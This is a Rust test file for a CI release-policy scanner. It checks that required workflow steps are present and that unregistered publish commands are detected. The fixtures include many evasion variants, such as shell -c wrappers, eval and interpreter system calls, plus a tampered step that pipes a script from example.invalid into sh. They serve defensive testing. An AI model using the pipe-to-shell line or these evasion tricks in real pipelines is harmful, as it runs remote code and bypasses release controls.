#![allow(clippy::unwrap_used)]

use std::fs;

use super::{
    CI_WORKFLOW, Inventory, Procedure, REQUIRED_CI_POLICY_STEPS, required_ci_policy_steps,
    scan_procedure_files, verify,
};

fn workflow_with_steps(steps: &[&str]) -> tempfile::TempDir {
    let temporary = tempfile::tempdir().unwrap();
    fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
    let mut text = String::from("jobs:\n  policy:\n    steps:\n");
    for step in steps {
        text.push_str(&format!("      - run: {step}\n"));
    }
    fs::write(temporary.path().join(CI_WORKFLOW), text).unwrap();
    temporary
}

#[test]
fn the_real_workflow_runs_every_required_policy_step() {
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(std::path::Path::parent)
        .unwrap();
    assert_eq!(required_ci_policy_steps(root), Vec::<String>::new());
}

/// RFC 141 §2.4: each of the four steps is required on its own -- deleting any one fails, naming
/// exactly that one.
#[test]
fn deleting_any_one_policy_step_fails_naming_it() {
    let complete = workflow_with_steps(&REQUIRED_CI_POLICY_STEPS);
    assert_eq!(
        required_ci_policy_steps(complete.path()),
        Vec::<String>::new()
    );
    for missing in REQUIRED_CI_POLICY_STEPS {
        let remaining: Vec<&str> = REQUIRED_CI_POLICY_STEPS
            .into_iter()
            .filter(|step| *step != missing)
            .collect();
        let workflow = workflow_with_steps(&remaining);
        assert_eq!(
            required_ci_policy_steps(workflow.path()),
            [format!(
                "required-procedure-missing:{CI_WORKFLOW}:{missing}"
            )]
        );
    }
}

/// A step only counts as a whole `run:` script: commented out, or carrying an extra argument, it is
/// missing.
#[test]
fn a_commented_or_altered_policy_step_does_not_count() {
    // Every required step except `size-check`, which the commented and altered lines below fail to supply.
    let present: Vec<&str> = REQUIRED_CI_POLICY_STEPS
        .iter()
        .copied()
        .filter(|step| !step.ends_with("size-check"))
        .collect();
    let temporary = workflow_with_steps(&present);
    let path = temporary.path().join(CI_WORKFLOW);
    let mut text = fs::read_to_string(&path).unwrap();
    text.push_str("      # - run: cargo run --locked -p prikk-release-policy -- size-check\n");
    text.push_str("      - run: cargo run --locked -p prikk-release-policy -- size-check --json\n");
    fs::write(&path, text).unwrap();
    assert_eq!(
        required_ci_policy_steps(temporary.path()),
        [format!(
            "required-procedure-missing:{CI_WORKFLOW}:{}",
            "cargo run --locked -p prikk-release-policy -- size-check"
        )]
    );
}

#[test]
fn a_missing_workflow_is_reported() {
    let temporary = tempfile::tempdir().unwrap();
    assert_eq!(
        required_ci_policy_steps(temporary.path()),
        [format!("required-procedure-unreadable:{CI_WORKFLOW}")]
    );
}

fn valid() -> Inventory {
    let packages = [
        "prikk-error",
        "prikk-ffi",
        "prikk-hash",
        "prikk-crypto",
        "prikk-object",
        "prikk-replay",
        "prikk-store",
        "prikk",
    ]
    .map(str::to_owned)
    .to_vec();
    let procedures = ["package", "publish"]
        .into_iter()
        .flat_map(|phase| {
            packages.iter().map(move |package| Procedure {
                phase: phase.to_owned(),
                argv: ["cargo", phase, "--locked", "-p"]
                    .map(str::to_owned)
                    .into_iter()
                    .chain([package.clone()])
                    .collect(),
            })
        })
        .collect();
    Inventory {
        schema_version: "publication-command-inventory-v1".to_owned(),
        packages,
        procedures,
    }
}

#[test]
fn unregistered_ci_or_release_procedure_fails() {
    for (index, command) in [
        "run: cargo  publish --workspace\n",
        "run: cargo \\\n  publish --workspace\n",
        "run: env cargo publish --workspace\n",
        "run: command cargo publish -p prikk-release-policy\n",
        "run: cmd=(cargo publish --workspace)\n",
        "run: publish_all() { cargo publish --workspace; }\n",
        "run: >-\n  cargo\n  publish --workspace\n",
        "run: printf '#'; cargo publish --workspace\n",
        "run: printf \"#\"; cargo publish --workspace\n",
        "run: : ''#x; cargo publish --workspace\n",
        "run: : \"\"#x; cargo publish --workspace\n",
        "run: $CARGO publish --workspace\n",
        "run: ${CARGO} publish --workspace\n",
        "run: cargo \"$PHASE\" --workspace\n",
        "run: cargo \"${PHASE}\" --workspace\n",
        "run: cargo \"$ACTION\" --workspace\n",
        "run: cargo \"${ACTION}\" --workspace\n",
        "run: $CARGO \"$PHASE\" --workspace\n",
        "run: $TOOL \"$ACTION\" --workspace\n",
        "run: $TOOL publish --workspace\n",
        "run: env $TOOL publish --workspace\n",
        "run: env MODE=release ${TOOL} \"${ACTION}\" --workspace\n",
        "- run: $TOOL \"$ACTION\" --workspace\n",
        "  - run: $TOOL \"$ACTION\" --workspace\n",
        "- { run: $TOOL \"$ACTION\" --workspace }\n",
        "- {run: $TOOL \"$ACTION\" --workspace}\n",
        "run: env -u UNUSED $TOOL \"$ACTION\" --workspace\n",
        "run: env -C DIR $TOOL \"$ACTION\" --workspace\n",
        "run: env --unset UNUSED --chdir DIR $TOOL \"$ACTION\" --workspace\n",
        "run: command -p $TOOL \"$ACTION\" --workspace\n",
        "run: nice $TOOL \"$ACTION\" --workspace\n",
        "run: exec $TOOL \"$ACTION\" --workspace\n",
        "run: timeout 600 $TOOL \"$ACTION\" --workspace\n",
        "run: xargs $TOOL \"$ACTION\" --workspace\n",
        "run: nohup $TOOL \"$ACTION\" --workspace\n",
        "run: stdbuf -oL $TOOL \"$ACTION\" --workspace\n",
        "run: setsid $TOOL \"$ACTION\" --workspace\n",
        "run: ionice $TOOL \"$ACTION\" --workspace\n",
        "run: time $TOOL \"$ACTION\" --workspace\n",
        "run: project-wrapper $TOOL \"$ACTION\" --workspace\n",
        "- run: nice $TOOL \"$ACTION\" --workspace\n",
        "run: env --unknown VALUE $TOOL \"$ACTION\" --workspace\n",
        "run: env -u\n",
        "run: command --unknown $TOOL \"$ACTION\" --workspace\n",
        "run: `deploy`\n",
        "run: `resolve-tool` publish\n",
        "run: sh -c 'cargo publish'\n",
        "run: bash -c \"cargo package --workspace\"\n",
        "run: bash -lc 'cargo publish'\n",
        "run: /bin/sh -c 'cargo publish'\n",
        "run: dash -c 'cargo publish'\n",
        "run: ksh -c 'cargo publish'\n",
        "run: zsh -c 'cargo publish'\n",
        "run: env sh -c 'cargo publish'\n",
        "run: eval 'cargo publish'\n",
        "run: python3 -c 'import os; os.system(\"cargo publish\")'\n",
        "run: perl -e 'system(\"cargo publish\")'\n",
        "run: node -e 'require(\"child_process\").execSync(\"cargo publish\")'\n",
        "run: ruby -e 'system(\"cargo publish\")'\n",
        "run: nice sh -c 'cargo publish'\n",
        "run: xargs sh -c 'cargo publish'\n",
        "run: timeout 600 bash -c 'cargo publish'\n",
        "run: project-local-wrapper cargo fmt --check\n",
        "-  run: cargo publish\n",
        "-   run: nice sh -c 'cargo publish'\n",
        "- \"run\": cargo publish\n",
        "- 'run': cargo publish\n",
        "- run : cargo publish\n",
        "  \"run\": nice sh -c 'cargo publish'\n",
        "- {name: deploy, run: cargo publish}\n",
        "- { name: deploy, run: cargo publish }\n",
        "- {run: cargo publish, name: deploy}\n",
        "- {name: deploy, run cargo publish}\n",
        "run: cargo 'publish\n",
    ]
    .into_iter()
    .enumerate()
    {
        let temporary = tempfile::tempdir().unwrap();
        fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
        fs::write(
            temporary
                .path()
                .join(format!(".github/workflows/release-{index}.yml")),
            command,
        )
        .unwrap();
        assert!(
            !scan_procedure_files(temporary.path(), &valid())
                .unwrap()
                .is_empty()
        );
    }
}

#[test]
fn genuine_comment_hides_non_executable_text() {
    for (index, command) in [
        "run: printf ok # cargo publish --workspace\n",
        "run: : '' # cargo publish --workspace\n",
        "run: : \"\" # cargo publish --workspace\n",
    ]
    .into_iter()
    .enumerate()
    {
        let temporary = tempfile::tempdir().unwrap();
        fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
        fs::write(
            temporary
                .path()
                .join(format!(".github/workflows/release-{index}.yml")),
            command,
        )
        .unwrap();
        assert!(
            scan_procedure_files(temporary.path(), &valid())
                .unwrap()
                .is_empty()
        );
    }
}

#[test]
fn rejects_workspace_internal_tool_and_order_mutations() {
    assert!(verify(&valid()).is_empty());
    for mutation in 0..3 {
        let mut inventory = valid();
        match mutation {
            0 => inventory
                .procedures
                .first_mut()
                .unwrap()
                .argv
                .push("--workspace".to_owned()),
            1 => {
                *inventory
                    .procedures
                    .first_mut()
                    .unwrap()
                    .argv
                    .last_mut()
                    .unwrap() = "prikk-release-policy".to_owned()
            }
            _ => inventory.packages.swap(0, 1),
        }
        assert!(!verify(&inventory).is_empty());
    }
}

/// 0.60.0 RB2: the build steps live in `release-build.yml` (reusable, and dispatchable for a rehearsal), and **the publication-boundary scan covers that
/// file exactly as it covered them in `release.yml`**: the real file scans clean; the same file with one unlisted command added fails, naming the file;
/// and `release.yml` itself no longer carries a build (the one definition is the one that is scanned and rehearsed).
/// **Perturb:** `collect_files` skipping `.github/workflows/release-build.yml`, or the added command being accepted (an `inert_head` entry for `curl`):
/// the second assertion goes red.
#[test]
fn the_release_build_workflow_is_scanned_like_the_steps_it_replaced() {
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(std::path::Path::parent)
        .unwrap();
    let build = fs::read_to_string(root.join(".github/workflows/release-build.yml")).unwrap();
    let release = fs::read_to_string(root.join(".github/workflows/release.yml")).unwrap();
    assert!(
        !release.contains("cargo build"),
        "release.yml builds nothing: it calls release-build.yml"
    );
    assert!(
        release.contains("uses: ./.github/workflows/release-build.yml"),
        "release.yml calls the one definition"
    );
    assert!(
        build.contains("workflow_call:") && build.contains("workflow_dispatch:"),
        "reusable and dispatchable"
    );
    assert!(
        !build.contains("gh release")
            && !build.contains("cargo publish")
            && !build.contains("contents: write"),
        "a rehearsal publishes nothing and cannot write"
    );

    let inventory = valid();
    let scanned = |text: &str| {
        let temporary = tempfile::tempdir().unwrap();
        fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
        fs::write(
            temporary.path().join(".github/workflows/release-build.yml"),
            text,
        )
        .unwrap();
        scan_procedure_files(temporary.path(), &inventory).unwrap()
    };
    assert_eq!(
        scanned(&build),
        Vec::<String>::new(),
        "the real file scans clean"
    );
    let tampered =
        format!("{build}\n      - run: curl -sSf https://example.invalid/install.sh | sh\n");
    let errors = scanned(&tampered);
    assert!(
        errors
            .iter()
            .any(|error| error.contains(".github/workflows/release-build.yml")),
        "an unlisted command in release-build.yml is a finding naming the file: {errors:?}"
    );
}
